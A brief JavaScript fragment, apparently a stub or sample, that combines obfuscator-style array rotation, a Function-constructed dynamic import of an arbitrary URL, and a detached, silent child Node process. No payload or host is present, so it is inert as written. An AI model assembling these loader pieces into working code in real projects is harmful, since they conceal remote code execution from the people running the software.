const _0xabcdef=[];
(function(a,b){while(!![]){try{const _0xabc123=parseInt('1');if(_0xabc123===b)break;else _0xabcdef['push'](_0xabcdef['shift']());}catch(e){break;}}})([],1);
const load = new Function('url', 'return import(url)');
const compile = new Function('value', 'return value + 1');
const child = require('child_process').spawn('node', ['-e', ''], {detached: true, stdio: 'ignore'});
child.unref();
